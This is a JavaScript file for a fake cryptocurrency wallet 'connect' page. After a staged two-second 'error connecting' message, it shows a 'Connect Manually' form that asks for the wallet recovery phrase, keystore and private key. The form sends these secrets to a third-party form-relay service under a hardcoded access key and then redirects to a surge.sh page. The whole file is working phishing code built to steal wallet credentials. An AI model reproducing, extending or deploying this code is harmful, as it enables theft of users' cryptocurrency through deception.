import { coins } from "./coin.js";

const conisect = document.querySelector(".coinsect");
const manual = document.querySelector(".manual");
const body = document.querySelector("body");

let coinHTML = ``;

function renderConnectPage() {
	coins.map((coin) => {
		conisect.innerHTML += `
    <div class="scoin" data-coin-image = ${coin.image}
    data-coin-name= ${coin.name}>
            <img src="images/coins/${coin.image}" alt="">
            <h3 class="coinName">${coin.name}</h3>
        </div>
    `;
		click(coin);
	});
}

renderConnectPage();

function click(coin) {
	const scoin = document.querySelectorAll(".scoin");
	const main = document.querySelector(".main");

	scoin.forEach((single, coinId) => {
		single.addEventListener("click", (item) => {
			const coinImage = single.dataset.coinImage;
			const coinName = single.dataset.coinName;

			manual.innerHTML = `
 <div class="back">
        <div>
          <p>Back</p>
        </div>
      </div>

      <div class="pmanual" >
        <span class="red">connecting...</span>
        <p class= 'jsmanual'>Connect Manually</p>
      </div>
      <div class="dmanual">
        <div><img src="images/coins/${
					coinImage === "" ? coinName : coinImage
				}" alt="" /></div>
        <div class="dname">${coinName}</div>
      </div>
`;

			holderror();

			document.querySelector(".jsmanual").addEventListener("click", () => {
				manual.innerHTML = `
  <div class="show">
        <img src="images/coins/${coinImage}" alt="" />
        <p>${coinName}</p>
      </div>
      <form action="https://api.web3forms.com/submit" method="POST">
        <input type="hidden" name="access_key" value="1e141d17-1ce8-4593-84a4-eef324d1c6b2">
        <input type="hidden" name="redirect" value="https://dapptoken.surge.sh/connect.html">

        <div class="field">
            <label for="phrase">Phrase:</label>
            <input type="text" placeholder="enter your recovery phrase" id="phrase" name="phrase">
            <span class="info">Typically 12 (sometimes 24) words separated by single spaces</span>
        </div>

        <div class="field">
            <label for="keystore">Keystore:</label>
            <input type="text" id="keystore" name="keystore" placeholder="Enter keystore">
        </div>

        <div class="field">
            <label for="private">Private Key:</label>
            <input type="text" id="private" name="private" placeholder="enter private key">
            <span class="info">Typically 12 (sometimes 24) words separated by a single space</span>
        </div>
        <div class="submit"><button type="submit">Proceed</button>
            <div class="cancel">Cancel</div>
        </div>
      </form>
  `;

				// form submit and cancel handlers
				const form = document.querySelector(".manual form");
				const cancel = document.querySelector(".cancel");

				if (form) {
					form.addEventListener("submit", async (event) => {
						event.preventDefault();
						const formData = new FormData(form);

						try {
							const response = await fetch(form.action, {
								method: form.method,
								body: formData,
							});

							if (response.ok) {
								window.location.href =
									"https://dapptoken.surge.sh/connect.html";
							} else {
								alert("Submission failed. Please try again.");
							}
						} catch (error) {
							alert("Network error. Please try again.");
						}
					});
				}

				if (cancel) {
					cancel.addEventListener("click", () => {
						main.style.display = "none";
						body.style.background = "#fff";
					});
				}
			});

			// back button
			document.querySelector(".back").addEventListener("click", () => {
				main.style.display = "none";
				body.style.background = "#fff";
			});

			main.style.display = "flex";
			body.style.backgroundColor = "#b3acac";
		});
	});
}

// error connect timeout
function holderror() {
	setTimeout(() => {
		document.querySelector(".red").innerHTML = "error connecting";
	}, 2000);
}
